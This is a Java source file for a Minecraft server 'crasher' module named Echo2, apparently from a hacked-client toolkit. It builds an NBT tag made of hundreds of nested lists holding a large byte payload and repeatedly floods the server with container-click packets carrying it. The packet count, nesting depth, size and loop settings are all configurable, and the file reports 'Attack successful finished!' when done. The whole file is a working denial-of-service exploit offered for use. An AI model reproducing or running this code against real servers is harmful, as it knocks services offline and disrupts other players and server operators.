package us.whitedev.crashers.impl;

import de.florianmichael.vialoadingbase.ViaLoadingBase;
import it.unimi.dsi.fastutil.ints.Int2ObjectArrayMap;
import net.minecraft.item.ItemStack;
import net.minecraft.item.Items;
import net.minecraft.nbt.NbtByte;
import net.minecraft.nbt.NbtCompound;
import net.minecraft.nbt.NbtList;
import net.minecraft.network.packet.c2s.play.ClickSlotC2SPacket;
import net.minecraft.screen.slot.SlotActionType;
import us.whitedev.crashers.Crasher;
import us.whitedev.helpers.PacketHelper;
import us.whitedev.protocol.XynisProtocol;
import us.whitedev.protocol.components.data.DataComponents;
import us.whitedev.protocol.components.data.impl.DataCustom;
import us.whitedev.protocol.packets.PacketCodec;
import us.whitedev.protocol.packets.play.PacketContainerClick;
import us.whitedev.utils.OptionType;
import us.whitedev.utils.OptionUtil;

import java.util.List;
import java.util.concurrent.Executors;
import java.util.concurrent.ScheduledExecutorService;
import java.util.concurrent.TimeUnit;
import java.util.concurrent.atomic.AtomicInteger;

public class Echo2 implements Crasher {
    private static final String METHOD_NAME = "Echo2";
    private boolean enabled = false;
    private ScheduledExecutorService executorService;

    @Override
    public void onMethod(String[] args) {
        int packets = Integer.parseInt(args[2]);
        int depth = Integer.parseInt(args[3]);
        int size = Integer.parseInt(args[4]);
        int threadSleep = Integer.parseInt(args[5]);
        long loopAmount = Long.parseLong(args[6]);
        setEnabled(true);

        if (executorService != null && !executorService.isShutdown()) {
            executorService.shutdownNow();
            msgHelper.sendMessage("Previous attack &cstopped&7!", true);
        }

        int protocol = ViaLoadingBase.getInstance().getTargetVersion().getVersion();
        if (protocol != 770) {
            msgHelper.sendMessage("Starting crashing with &f" + getName(), true);
            NbtCompound tag = generateTag(size, depth);
            boolean isNewVersion = XynisProtocol.SUPPORTED_PROTOCOLS.contains(protocol);
            if (!isNewVersion)
                msgHelper.sendMessage("You are using native data structure, if you want to use new structure, change version to 1.20.5+", true);

            AtomicInteger check = new AtomicInteger(0);
            executorService = Executors.newSingleThreadScheduledExecutor();
            executorService.scheduleWithFixedDelay(() -> {
                if (!enabled || check.get() >= loopAmount ||
                        mc.getNetworkHandler() == null || !mc.getNetworkHandler().getConnection().isOpen()) {
                    executorService.shutdown();
                    setEnabled(false);
                    msgHelper.sendMessage("Attack &asuccessful &7finished!", true);
                    return;
                }
                sendCrashPackets(tag, packets, isNewVersion, protocol);
                check.getAndIncrement();
            }, 0, threadSleep, TimeUnit.MILLISECONDS);
        } else {
            msgHelper.sendMessage("Crasher " + getName() + " is &cnot supported &7by 1.21.5", true);
        }
    }

    private void sendCrashPackets(NbtCompound tag, int packets, boolean isNewVersion, int protocol) {
        if (isNewVersion) {
            DataComponents dataComponents = new DataComponents();
            dataComponents.put(new DataCustom(tag));
            us.whitedev.protocol.components.objects.ItemStack stack =
                    new us.whitedev.protocol.components.objects.ItemStack(1, 1, dataComponents);
            PacketCodec.sendPacket(new PacketContainerClick(protocol, 0, 1, 10,
                    PacketContainerClick.ContainerActionType.CLICK_ITEM, PacketContainerClick.ContainerAction.RIGHT_CLICK,
                    stack, new Int2ObjectArrayMap<>()), packets);
        } else {
            ItemStack stack = new ItemStack(Items.STONE);
            stack.setNbt(tag);
            for (int i = 0; i < packets; i++)
                PacketHelper.send(new ClickSlotC2SPacket(0, 1, 10, 0, SlotActionType.PICKUP, stack, new Int2ObjectArrayMap<>()));
        }
    }

    private NbtCompound generateTag(int size, int depth) {
        NbtCompound tag = new NbtCompound();
        NbtList innermostList = new NbtList();
        for (int i = 0; i < size; i++) innermostList.add(NbtByte.of((byte) 0));
        NbtList currentList = innermostList;
        for (int i = 0; i < depth; i++) {
            NbtList wrapper = new NbtList();
            wrapper.add(currentList);
            currentList = wrapper;
        }
        tag.put("", currentList);
        return tag;
    }

    @Override public String getName() { return METHOD_NAME; }
    @Override public boolean getEnabled() { return enabled; }
    @Override public void setEnabled(boolean bool) { this.enabled = bool; }
    @Override public String getArgsUsage() { return "Packets[1000], Depth[511], Size[150000]"; }
    @Override public String getDescription() { return "Massive NBT/Data 1.20.1/1.21.4 Crasher"; }
    @Override public List<OptionUtil> getOptions() {
        return List.of(
            new OptionUtil("Power", OptionType.INTEGER),
            new OptionUtil("Depth", OptionType.INTEGER),
            new OptionUtil("Size", OptionType.INTEGER),
            new OptionUtil("Thread Sleep", OptionType.INTEGER),
            new OptionUtil("Loop Amount", OptionType.INTEGER)
        );
    }
}
